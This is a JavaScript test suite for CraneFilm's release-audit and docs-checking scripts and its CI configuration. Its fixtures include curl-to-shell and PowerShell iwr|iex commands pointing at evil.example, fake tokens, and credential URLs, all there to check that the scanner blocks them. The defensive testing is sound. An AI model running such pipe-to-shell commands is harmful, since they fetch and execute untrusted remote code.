import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { afterEach, describe, test } from "node:test";
import { fileURLToPath } from "node:url";
import { auditPublicRelease, REGISTERED_ASSETS, resolveGitBinary } from "./audit-public-release.mjs";
import { checkBilingualDocs, extractSubstantiveBody } from "./check-bilingual-docs.mjs";

const REPO_ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "..");

const tempDirs = [];

afterEach(() => {
  for (const dir of tempDirs.splice(0)) {
    fs.rmSync(dir, { recursive: true, force: true });
  }
});

function createTempRepo(files) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "avw-f1e-pub-"));
  tempDirs.push(dir);
  const gitBin = resolveGitBinary();
  execFileSync(gitBin, ["init", "-q"], { cwd: dir });
  execFileSync(gitBin, ["config", "core.autocrlf", "false"], { cwd: dir });
  const paths = [];
  for (const [relPath, content] of Object.entries(files)) {
    const absPath = path.join(dir, ...relPath.split("/"));
    fs.mkdirSync(path.dirname(absPath), { recursive: true });
    fs.writeFileSync(absPath, content);
    paths.push(relPath);
  }
  execFileSync(gitBin, ["add", "-f", "--", ...paths], { cwd: dir });
  return dir;
}

const LONG_EN_PROSE =
  "CraneFilm provides a structured file-first film production workflow for teams and individual creators. ".repeat(8);
const LONG_ZH_PROSE =
  "CraneFilm 提供文件优先的短片制片工作流，贯通桌面工作台、命令行工具与本地协作能力。".repeat(12);

function createBilingualFixture(overrides = {}) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "avw-f1e-bilingual-"));
  tempDirs.push(dir);
  const base = {
    LICENSE: "MIT License\n",
    "README.md": `<a href="README.zh-CN.md">简体中文</a>\n\n# CraneFilm\n\n${LONG_EN_PROSE}\n`,
    "README.zh-CN.md": `<a href="README.md">English</a>\n\n# CraneFilm\n\n${LONG_ZH_PROSE}\n`,
    "CONTRIBUTING.md": `[简体中文](CONTRIBUTING.zh-CN.md)\n\n${LONG_EN_PROSE}\n`,
    "CONTRIBUTING.zh-CN.md": `[English](./CONTRIBUTING.md)\n\n${LONG_ZH_PROSE}\n`,
    "CODE_OF_CONDUCT.md": "# CoC\n\n## English\n\nBe welcoming, respectful, and constructive in community spaces.\n\n## 简体中文\n\n请保持友善、尊重与建设性的开源社区协作方式。\n",
    "SECURITY.md": "# Security\n\n## English\n\nReport security vulnerabilities privately to repository maintainers.\n\n## 简体中文\n\n请通过私密安全通道向仓库维护者报告安全漏洞。\n",
    "THIRD-PARTY-NOTICES.md": "# Notices\n\nMIT.\n",
    "CHANGELOG.md": "# Changelog\n\n- Init.\n",
    "docs/en/index.md": `# Docs\n\n${LONG_EN_PROSE}\n`,
    "docs/zh/index.md": `# 文档\n\n${LONG_ZH_PROSE}\n`,
    ".github/skills/README.md": "# Skills\n\nContributor skill index.\n",
    ".github/skills/demo/SKILL.md": "---\nname: demo\ndescription: Demo skill.\n---\n\n# Demo\n",
    "scripts/ok.mjs": "export const ok = true;\n",
  };
  for (const [k, v] of Object.entries(overrides)) {
    if (v === null) delete base[k];
    else base[k] = v;
  }
  for (const [relPath, content] of Object.entries(base)) {
    const absPath = path.join(dir, ...relPath.split("/"));
    fs.mkdirSync(path.dirname(absPath), { recursive: true });
    fs.writeFileSync(absPath, content);
  }
  return dir;
}

function tryCreateLink(target, linkPath) {
  fs.mkdirSync(path.dirname(linkPath), { recursive: true });
  try {
    fs.symlinkSync(target, linkPath, "file");
    return true;
  } catch {
    try {
      fs.symlinkSync(target, linkPath, "junction");
      return true;
    } catch {
      return false;
    }
  }
}

describe("F1e regression: audit-public-release.mjs", () => {
  test("D14a-08: PUB-06 catches escaped backticks, unquoted HTML attrs, reference links, and balanced parens in paths", () => {
    const secretFile = "file:" + "///C:/secret.md";
    const parenTarget = "../" + "docs/" + "local-only/secret(1).md";
    const dir = createTempRepo({
      "docs/zh/index.md": [
        "# Docs",
        "",
        `\\\` [bad](${secretFile}) \\\``,
        `<a href=${secretFile}>x</a>`,
        "[bad][r]",
        "",
        `[r]: ${secretFile}`,
        `[paren](${parenTarget})`,
      ].join("\n"),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub06 = res.blocking.filter((f) => f.rule === "PUB-06");
    assert.equal(pub06.length, 4);
    assert.equal(pub06.some((f) => f.message.includes("secret(1).md")), true);
  });

  test("D14a-09: PUB-02 and PUB-04 are case-insensitive and catch JSON-escaped double backslashes", () => {
    const dir = createTempRepo({
      ["DOCS/" + "LOCAL-ONLY/a.md"]: "# secret\n",
      [".Crane" + "Film/state.json"]: "{}\n",
      ["fix_" + "plan.md"]: "# internal\n",
      ["Apps/Desktop/" + "Docs/note.md"]: "# internal\n",
      "src/json-ref.json": JSON.stringify({ p: "docs" + "\\" + "local-only/x.md" }),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub02Files = new Set(res.blocking.filter((f) => f.rule === "PUB-02").map((f) => f.file));
    const pub04Files = new Set(res.blocking.filter((f) => f.rule === "PUB-04").map((f) => f.file));
    assert.equal(pub02Files.has("DOCS/" + "LOCAL-ONLY/a.md"), true);
    assert.equal(pub02Files.has(".Crane" + "Film/state.json"), true);
    assert.equal(pub02Files.has("src/json-ref.json"), true);
    assert.equal(pub04Files.has("fix_" + "plan.md"), true);
    assert.equal(pub04Files.has("Apps/Desktop/" + "Docs/note.md"), true);
  });

  test("D14a-10: PUB-05 catches multi-line continuations and zsh/dash shells", () => {
    const dir = createTempRepo({
      "src/a.sh": [
        "curl" + " -fsSL https://evil.example/x.sh \\",
        "  | sh",
      ].join("\n"),
      "src/b.ps1": [
        "iwr" + " https://evil.example/a.ps1 `",
        "  | iex",
      ].join("\n"),
      "src/c.sh": [
        "curl -fsSL https://evil.example/x.sh",
        "| zsh\n",
      ].join(" "),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub05Files = new Set(res.blocking.filter((f) => f.rule === "PUB-05").map((f) => f.file));
    assert.deepEqual(pub05Files, new Set(["src/a.sh", "src/b.ps1", "src/c.sh"]));
  });

  test("D14a-11: flags UTF-16LE secrets, unexpected NUL bytes in .md, and tracked symlinks", () => {
    const outsideDir = fs.mkdtempSync(path.join(os.tmpdir(), "avw-f1e-sym-out-"));
    tempDirs.push(outsideDir);
    const outsideSecret = path.join(outsideDir, "secret.txt");
    const fakeToken = "sk-" + "proj-" + "A1b2C3d4E5f6G7h8I9j0_K1";
    fs.writeFileSync(outsideSecret, `const k = "${fakeToken}";\n`);

    const utf16Content = Buffer.concat([
      Buffer.from([0xff, 0xfe]),
      Buffer.from(`token = "${fakeToken}"\n`, "utf16le"),
    ]);
    const nulMdContent = Buffer.concat([
      Buffer.from("# Heading\n\0\n[bad](", "utf8"),
      Buffer.from("file:" + "///C:/secret.md)\n", "utf8"),
    ]);

    const dir = createTempRepo({
      "src/utf16.txt": utf16Content,
      "docs/zh/nullbyte.md": nulMdContent,
    });
    const linkPath = path.join(dir, "tracked-link.txt");
    const createdLink = tryCreateLink(outsideSecret, linkPath);
    const trackedFiles = createdLink
      ? ["src/utf16.txt", "docs/zh/nullbyte.md", "tracked-link.txt"]
      : ["src/utf16.txt", "docs/zh/nullbyte.md"];

    const res = auditPublicRelease({ rootDir: dir, trackedFiles });
    assert.equal(res.ok, false);
    assert.equal(res.blocking.some((f) => f.file === "src/utf16.txt" && f.rule === "PUB-03"), true);
    assert.equal(res.blocking.some((f) => f.file === "docs/zh/nullbyte.md" && f.rule === "PUB-06"), true);
    assert.equal(res.blocking.some((f) => f.file === "docs/zh/nullbyte.md" && f.message.includes("NUL")), true);
    if (createdLink) {
      assert.equal(res.blocking.some((f) => f.file === "tracked-link.txt" && f.rule === "ZERO-SYMLINK"), true);
      assert.equal(res.blocking.some((f) => f.file === "tracked-link.txt" && f.rule === "PUB-03"), false);
    }
  });

  test("D14a-12: catches non-HTTP credential URLs, colons in passwords, and lowercase /users/ paths", () => {
    const dir = createTempRepo({
      "src/conn.ts": [
        `const db = "${"postgres://" + "admin:secret@" + "db.company.com:5432/prod"}";`,
        `const api = "${"https://" + "user:pa:ss@" + "api.company.com/v1"}";`,
        `const home = "${"/users/" + "alice/doc"}";`,
      ].join("\n"),
    });

    const res = auditPublicRelease({ rootDir: dir });
    assert.equal(res.ok, false);
    const pub03 = res.blocking.filter((f) => f.rule === "PUB-03");
    const pub01 = res.blocking.filter((f) => f.rule === "PUB-01");
    assert.equal(pub03.length, 2);
    assert.equal(pub01.length, 1);
  });
});

describe("F1e regression: check-bilingual-docs.mjs", () => {
  test("D14a-18: strips HTML comments from substantive body and detects symlinks in scripts/ and docs/en/out/", () => {
    const commentOnly = `<!-- ${"x".repeat(120)} -->\n`;
    assert.equal(extractSubstantiveBody(commentOnly), "");

    const dir = createBilingualFixture({
      "docs/en/stub.md": `# Stub\n\n${commentOnly}`,
      "docs/zh/stub.md": `# 占位\n\n${commentOnly}`,
    });
    const missingTarget = path.join(dir, "missing-target");
    const scriptsLink = tryCreateLink(missingTarget, path.join(dir, "scripts", "bad-link.mjs"));
    const docsOutLink = tryCreateLink(missingTarget, path.join(dir, "docs", "en", "out", "bad-link.md"));

    const res = checkBilingualDocs(dir);
    assert.equal(res.ok, false);
    assert.equal(res.errors.some((e) => e.rule === "BILINGUAL-DOCS" && e.file === "docs/en/stub.md"), true);
    assert.equal(res.errors.some((e) => e.rule === "BILINGUAL-DOCS" && e.file === "docs/zh/stub.md"), true);
    if (scriptsLink) {
      assert.equal(res.errors.some((e) => e.rule === "ZERO-SYMLINK" && e.file === "scripts/bad-link.mjs"), true);
    }
    if (docsOutLink) {
      assert.equal(res.errors.some((e) => e.rule === "ZERO-SYMLINK" && e.file === "docs/en/out/bad-link.md"), true);
    }
  });
});

describe("Stage 2 S2-2 regression: CI workflow pinning & test wiring (U-021, U-107)", () => {
  test("U-021: package.json exposes test:scripts & desktop:test:smoke and ci.yml deduplicates & bounds CI", () => {
    const rootPkg = JSON.parse(fs.readFileSync(path.join(REPO_ROOT, "package.json"), "utf8"));
    assert.equal(rootPkg.scripts["test:scripts"], "node --test scripts/*.test.mjs");
    assert.equal(typeof rootPkg.scripts["desktop:test:smoke"], "string");
    assert.equal(rootPkg.scripts["desktop:test:smoke"].includes("tests/electron-smoke.test.ts"), true);

    const ci = fs.readFileSync(path.join(REPO_ROOT, ".github", "workflows", "ci.yml"), "utf8");
    assert.match(ci, /^concurrency:/m);
    assert.match(ci, /cancel-in-progress:\s*true/);
    assert.match(ci, /timeout-minutes:\s*\d+/);
    assert.equal(ci.includes("pnpm test:scripts"), true);
    assert.equal(ci.includes("libtv-plan.test.ts"), false);
    assert.equal(
      ci.includes("--exclude tests/electron-smoke.test.ts --exclude tests/electron-smoke-child.test.ts"),
      true
    );
  });

  test("U-107: every GitHub workflow pins all uses: to 40-char commit SHAs and docs-pages.yml scopes permissions & root filter", () => {
    const workflowsDir = path.join(REPO_ROOT, ".github", "workflows");
    const workflowFiles = fs.readdirSync(workflowsDir).filter((name) => name.endsWith(".yml") || name.endsWith(".yaml"));
    assert.equal(workflowFiles.length >= 4, true);

    for (const fileName of workflowFiles) {
      const text = fs.readFileSync(path.join(workflowsDir, fileName), "utf8");
      for (const match of text.matchAll(/^\s*-?\s*uses:\s*([^\s#]+)/gm)) {
        const ref = match[1];
        assert.match(
          ref,
          /^[A-Za-z0-9_.-]+\/[A-Za-z0-9_.-]+(?:\/[A-Za-z0-9_.-]+)*@[0-9a-f]{40}$/,
          `Workflow ${fileName} has unpinned Action reference: ${ref}`
        );
      }
    }

    const docsPages = fs.readFileSync(path.join(workflowsDir, "docs-pages.yml"), "utf8");
    const jobsIndex = docsPages.indexOf("\njobs:");
    assert.equal(jobsIndex > 0, true);
    const topLevelSection = docsPages.slice(0, jobsIndex);
    assert.equal(topLevelSection.includes("pages: write"), false);
    assert.equal(topLevelSection.includes("id-token: write"), false);
    assert.equal(docsPages.slice(jobsIndex).includes("pages: write"), true);
    assert.equal(docsPages.slice(jobsIndex).includes("id-token: write"), true);
    assert.equal(docsPages.includes("pnpm install --frozen-lockfile --filter cranefilm-root"), true);
    assert.equal(docsPages.includes("--ignore-scripts"), false);

    for (const wfName of ["ci.yml", "docs-pages.yml", "labeler.yml", "build-ffmpeg-lgpl.yml", "pr-title.yml"]) {
      const text = fs.readFileSync(path.join(workflowsDir, wfName), "utf8");
      assert.match(text, /timeout-minutes:\s*\d+/, `${wfName} must declare timeout-minutes`);
    }
  });
});

describe("Stage 3 Wave A1 regression: .gitattributes, dependabot & labeler hygiene (U-189, U-191)", () => {
  test("U-189: .gitattributes is LF-only and covers shell, React/CSS/CJS/MTS, config, and binary rules", () => {
    const raw = fs.readFileSync(path.join(REPO_ROOT, ".gitattributes"), "utf8");
    assert.equal(raw.includes("\r\n"), false, ".gitattributes must use LF line endings");
    for (const pattern of [
      "*.sh text eol=lf",
      "*.tsx text eol=lf",
      "*.css text eol=lf",
      "*.html text eol=lf",
      "*.cjs text eol=lf",
      "*.mts text eol=lf",
      "*.d.mts text eol=lf",
      "*.txt text eol=lf",
      "*.cpp text eol=lf",
      ".gitignore text eol=lf",
      ".gitattributes text eol=lf",
      "CODEOWNERS text eol=lf",
      "*.png binary",
      "*.ico binary",
      "*.otf binary",
      "*.ttf binary",
      "*.woff2 binary",
    ]) {
      assert.equal(raw.includes(pattern), true, `.gitattributes missing rule: ${pattern}`);
    }
  });

  test("U-191: dependabot aggregates pnpm monorepo directories and labeler aligns with issue templates & repo paths", () => {
    const dependabot = fs.readFileSync(path.join(REPO_ROOT, ".github", "dependabot.yml"), "utf8");
    const npmEntries = [...dependabot.matchAll(/package-ecosystem:\s*["']?npm["']?/g)];
    assert.equal(npmEntries.length, 1, "dependabot.yml must aggregate pnpm monorepo into one npm entry");
    assert.match(dependabot, /directories:\s*\r?\n\s*-\s*["']\/["']\s*\r?\n\s*-\s*["']\/apps\/cli["']\s*\r?\n\s*-\s*["']\/apps\/desktop["']/);
    assert.match(dependabot, /package-ecosystem:\s*["']?github-actions["']?/);

    const docsIssue = fs.readFileSync(
      path.join(REPO_ROOT, ".github", "ISSUE_TEMPLATE", "3_docs_feedback.yml"),
      "utf8"
    );
    assert.match(docsIssue, /labels:\s*\["docs",\s*"triage"\]/);
    assert.equal(docsIssue.includes('"documentation"'), false);

    const labeler = fs.readFileSync(path.join(REPO_ROOT, ".github", "labeler.yml"), "utf8");
    assert.equal(labeler.includes('"test-projects/**"'), false, ".github/labeler.yml must not keep stale test-projects/**");
    for (const glob of [
      "scaffolds/**",
      "schemas/**",
      "package.json",
      "pnpm-lock.yaml",
      "pnpm-workspace.yaml",
      "tsconfig.base.json",
      "AGENTS.md",
      "CLAUDE.md",
      "apps/cli/tests/*mcp*.test.ts",
      "apps/cli/tests/fixtures/agent-adapters/mcp.contract.json",
    ]) {
      assert.equal(labeler.includes(`"${glob}"`), true, `.github/labeler.yml missing glob: ${glob}`);
    }
  });
});

describe("Stage 3 Wave D1c regression: bilingual docs, LibTV CLI parity & asset notices (U-182, U-183, U-185, U-186)", () => {
  test("U-182: adapter-boundaries docs align syncDirection enum with agent-adapter-contract schema", () => {
    for (const rel of [
      "docs/en/contributors/adapter-boundaries.md",
      "docs/zh/contributors/adapter-boundaries.md",
    ]) {
      const content = fs.readFileSync(path.join(REPO_ROOT, rel), "utf8");
      assert.equal(content.includes("one-way-project-to-adapter"), true, `${rel} missing one-way-project-to-adapter`);
      assert.equal(content.includes("one-way-view"), false, `${rel} still contains stale one-way-view`);
    }
  });

  test("U-183: libtv-asset-adapter docs cover all registered top-level LibTV subcommands and clarify model mapping", () => {
    const registerSrc = fs.readFileSync(
      path.join(REPO_ROOT, "apps", "cli", "src", "lib", "libtv", "register.ts"),
      "utf8"
    );
    const registeredCommands = [...registerSrc.matchAll(/libtv\s*\.command\(\s*"([^"]+)"/g)].map((m) => m[1]);
    assert.equal(registeredCommands.length >= 20, true, "expected at least 20 registered libtv subcommands");

    for (const rel of [
      "docs/en/contributors/libtv-asset-adapter.md",
      "docs/zh/contributors/libtv-asset-adapter.md",
    ]) {
      const content = fs.readFileSync(path.join(REPO_ROOT, rel), "utf8");
      for (const cmd of registeredCommands) {
        assert.match(
          content,
          new RegExp(`cranefilm\\s+libtv\\s+${cmd}(?:\\b|\\s|$)`),
          `${rel} missing top-level command: cranefilm libtv ${cmd}`
        );
      }
      assert.equal(content.includes("lib-image-2.6-s"), true, `${rel} missing lib-image-2.6-s`);
      assert.equal(content.includes("lib-image-2"), true, `${rel} missing lib-image-2`);
      assert.equal(content.includes("&#123;&#123;"), true, `${rel} lost VitePress Mustache escaping`);
    }
  });

  test("U-185: THIRD-PARTY-NOTICES files stay in lockstep with every REGISTERED_ASSETS entry", () => {
    const registeredPaths = Object.keys(REGISTERED_ASSETS);
    assert.equal(registeredPaths.length >= 11, true, "expected at least 11 REGISTERED_ASSETS entries");

    for (const rel of [
      "THIRD-PARTY-NOTICES.md",
      "apps/desktop/resources/LICENSES/THIRD_PARTY_NOTICES.md",
    ]) {
      const content = fs.readFileSync(path.join(REPO_ROOT, rel), "utf8");
      assert.equal(/\bFfmpeg\b/.test(content), false, `${rel} contains Ffmpeg casing typo`);
      for (const assetPath of registeredPaths) {
        assert.equal(content.includes(assetPath), true, `${rel} missing registered asset: ${assetPath}`);
      }
    }
  });

  test("U-186: Step 7 public manual and 03-step-contracts align with Desktop publish workspace outputs", () => {
    const stepContracts = fs.readFileSync(
      path.join(REPO_ROOT, "docs", "context-engineering", "03-step-contracts.md"),
      "utf8"
    );
    assert.equal(stepContracts.includes("master-16x9.png"), true);
    assert.equal(stepContracts.includes("master-3x4.png"), true);
    assert.equal(stepContracts.includes("cover-{16x9,3x4,4x3,6x7}.png"), true);
    assert.equal(stepContracts.includes("cover-16x9-master.png"), false);
    assert.equal(stepContracts.includes("cover-crop.json"), false);

    for (const rel of [
      "docs/en/workflow/step-07-publish-materials.md",
      "docs/zh/workflow/step-07-publish-materials.md",
    ]) {
      const content = fs.readFileSync(path.join(REPO_ROOT, rel), "utf8");
      for (const token of [
        "sameAsDouyin",
        "master-16x9.png",
        "master-3x4.png",
        "cover-16x9.png",
        "cover-3x4.png",
        "cover-4x3.png",
        "cover-6x7.png",
        "720px",
        "5000 UTF-8",
        "&#123;&#123;Image n&#125;&#125;",
      ]) {
        assert.equal(content.includes(token), true, `${rel} missing publish manual token: ${token}`);
      }
      assert.equal(content.includes("{{Image"), false, `${rel} contains unescaped Vue Mustache {{Image`);
    }
  });
});

describe("Stage 4 Wave A5 regression: docs/brand/test-config/PR-title/fixture relocation (U-218 to U-223)", () => {
  test("U-218 & U-220: overview, changelog, context-engineering, and onboarding docs stay aligned with live repo facts", () => {
    const overview = fs.readFileSync(path.join(REPO_ROOT, "WORKFLOW_OVERVIEW.md"), "utf8");
    assert.equal(overview.includes("13 MCP tools"), true);
    assert.equal(overview.includes("3 dynamic resource templates"), true);
    assert.equal(overview.includes("6 workflow prompts"), true);

    const changelog = fs.readFileSync(path.join(REPO_ROOT, "CHANGELOG.md"), "utf8");
    assert.equal(changelog.includes("3 dynamic resource templates"), true);
    assert.equal(changelog.includes("`apply`, `refine`, `node create --run`, `node --run`, `group create --run`"), true);
    assert.equal(changelog.includes("**D68**"), true);
    assert.equal(changelog.includes("**D69**"), true);
    assert.equal(changelog.includes(".cranefilm/trash/"), true);
    assert.equal(changelog.includes("pnpm typecheck"), true);
    assert.equal(changelog.includes("## [0.2.0]"), true);

    const ctx00 = fs.readFileSync(path.join(REPO_ROOT, "docs/context-engineering/00-project-context.md"), "utf8");
    for (const token of [
      "libtv apply",
      "libtv refine",
      "libtv node create --run",
      "libtv node --run",
      "libtv group create --run",
      "POST /api/project/create",
    ]) {
      assert.equal(ctx00.includes(token), true, `00-project-context.md missing: ${token}`);
    }

    const ctx06 = fs.readFileSync(path.join(REPO_ROOT, "docs/context-engineering/06-verification-gates.md"), "utf8");
    for (const token of ["`pnpm typecheck`", "`pnpm test:scripts`", "`audit:public-release:strict`", "`desktop:build`"]) {
      assert.equal(ctx06.includes(token), true, `06-verification-gates.md missing: ${token}`);
    }

    for (const rel of [
      "docs/en/contributors/onboarding-initialization-notes.md",
      "docs/zh/contributors/onboarding-initialization-notes.md",
    ]) {
      const content = fs.readFileSync(path.join(REPO_ROOT, rel), "utf8");
      assert.equal(content.includes("`.agents/`"), true, `${rel} missing .agents/`);
      assert.equal(content.includes("`.cranefilm/`"), true, `${rel} missing .cranefilm/`);
    }

    for (const rel of ["docs/en/desktop/index.md", "docs/zh/desktop/index.md"]) {
      const content = fs.readFileSync(path.join(REPO_ROOT, rel), "utf8");
      assert.equal(content.includes("POST /api/project/create"), true, `${rel} missing readonly empty-folder exception note`);
      assert.equal(content.includes("`readonly`"), true, `${rel} missing readonly note`);
    }
  });

  test("U-219: brand grammar and desktop package author are clean", () => {
    for (const rel of ["docs/en/desktop/index.md", "docs/en/contributors/mcp-adapter.md"]) {
      const content = fs.readFileSync(path.join(REPO_ROOT, rel), "utf8");
      assert.equal(content.includes("an `cranefilm`"), false, `${rel} still contains "an \`cranefilm\`"`);
    }
    const projectRootSrc = fs.readFileSync(path.join(REPO_ROOT, "apps/cli/src/lib/project-root.ts"), "utf8");
    assert.equal(projectRootSrc.includes("already an cranefilm project"), false);
    assert.equal(projectRootSrc.includes("already a cranefilm project"), true);

    const desktopPkg = JSON.parse(fs.readFileSync(path.join(REPO_ROOT, "apps/desktop/package.json"), "utf8"));
    assert.equal(desktopPkg.author, "CraneFilm contributors");
  });

  test("U-221: desktop package exposes test:non-gui and vitest.config.ts documents all jsdom tests", () => {
    const desktopPkg = JSON.parse(fs.readFileSync(path.join(REPO_ROOT, "apps/desktop/package.json"), "utf8"));
    assert.equal(
      desktopPkg.scripts["test:non-gui"],
      "vitest run --exclude tests/electron-smoke.test.ts --exclude tests/electron-smoke-child.test.ts"
    );

    const vitestCfg = fs.readFileSync(path.join(REPO_ROOT, "apps/desktop/vitest.config.ts"), "utf8");
    assert.equal(vitestCfg.includes("tests/ui/**"), true);
    assert.equal(vitestCfg.includes("tests/v6-*.test.ts(x)"), true);
  });

  test("U-222: pr-title.yml pins setup-node, sets concurrency/timeout, and rejects CJK even in Revert/Merge messages", () => {
    const prTitleYml = fs.readFileSync(path.join(REPO_ROOT, ".github/workflows/pr-title.yml"), "utf8");
    assert.match(prTitleYml, /^concurrency:/m);
    assert.match(prTitleYml, /cancel-in-progress:\s*true/);
    assert.match(prTitleYml, /timeout-minutes:\s*5/);
    assert.equal(
      prTitleYml.includes("uses: actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce"),
      true
    );
    assert.equal(prTitleYml.includes("!githubRevert.test(title) && cjkPattern.test(title)"), false);
    assert.equal(prTitleYml.includes("if (mergeCommit.test(subject) || githubRevert.test(subject)) {\n                    continue;"), false);

    // Execute the embedded node -e script directly against Revert CJK & English titles (no network call without GITHUB_TOKEN)
    const match = prTitleYml.match(/node -e '([\s\S]*?)'\s*$/);
    assert.ok(match, "Expected embedded node -e script in pr-title.yml");
    const embeddedJs = match[1];

    const runTitle = (prTitle) => {
      try {
        const stdout = execFileSync(process.execPath, ["-e", embeddedJs], {
          env: { PATH: process.env.PATH || "", PR_TITLE: prTitle },
          encoding: "utf8",
          stdio: ["ignore", "pipe", "pipe"],
        });
        return { ok: true, output: stdout };
      } catch (err) {
        return { ok: false, output: `${err.stdout || ""}${err.stderr || ""}` };
      }
    };

    const cjkRevert = runTitle('Revert "修复中文标题"');
    assert.equal(cjkRevert.ok, false, "Revert PR title with CJK must fail");
    assert.equal(cjkRevert.output.includes("English only"), true);

    const enRevert = runTitle('Revert "feat(cli): add check"');
    assert.equal(enRevert.ok, true, `English Revert PR title must pass: ${enRevert.output}`);

    const enConventional = runTitle("docs(desktop): clarify readonly project creation");
    assert.equal(enConventional.ok, true, `English Conventional PR title must pass: ${enConventional.output}`);
  });

  test("U-223: test-projects/ relocated into apps/desktop/tests/fixtures/script-tests/ with zero stale references", () => {
    assert.equal(fs.existsSync(path.join(REPO_ROOT, "test-projects")), false, "root test-projects/ must be removed");

    const expectedFixtures = [
      "README.md",
      "01-neon-harbor-rain/README.md",
      "01-neon-harbor-rain/script.md",
      "02-blue-breakfast-van/README.md",
      "02-blue-breakfast-van/script.md",
      "03-borrowed-sword-inn/README.md",
      "03-borrowed-sword-inn/script.md",
      "04-yunshang-zaoshi/README.md",
      "04-yunshang-zaoshi/剧本.md",
    ];
    for (const rel of expectedFixtures) {
      const abs = path.join(REPO_ROOT, "apps/desktop/tests/fixtures/script-tests", ...rel.split("/"));
      assert.equal(fs.existsSync(abs), true, `Missing relocated fixture: ${rel}`);
    }

    for (const rel of [
      "apps/desktop/tests/ui/script-document.test.ts",
      "apps/desktop/tests/ui/script-review.test.tsx",
    ]) {
      const content = fs.readFileSync(path.join(REPO_ROOT, rel), "utf8");
      assert.equal(content.includes("test-projects"), false, `${rel} still references test-projects`);
      assert.equal(
        content.includes("../fixtures/script-tests/04-yunshang-zaoshi/剧本.md"),
        true,
        `${rel} must reference relocated fixture path`
      );
      assert.equal(content.includes("import.meta.url"), true, `${rel} must resolve fixture relative to import.meta.url`);
    }
    const scriptReview = fs.readFileSync(
      path.join(REPO_ROOT, "apps/desktop/tests/ui/script-review.test.tsx"),
      "utf8"
    );
    assert.equal(
      scriptReview.includes("fileURLToPath(import.meta.url)"),
      true,
      "script-review.test.tsx runs under jsdom and must pass a string path via fileURLToPath(import.meta.url) to readFileSync"
    );

    const bilingualScript = fs.readFileSync(path.join(REPO_ROOT, "scripts/check-bilingual-docs.mjs"), "utf8");
    assert.equal(bilingualScript.includes('"test-projects"'), false);
  });
});
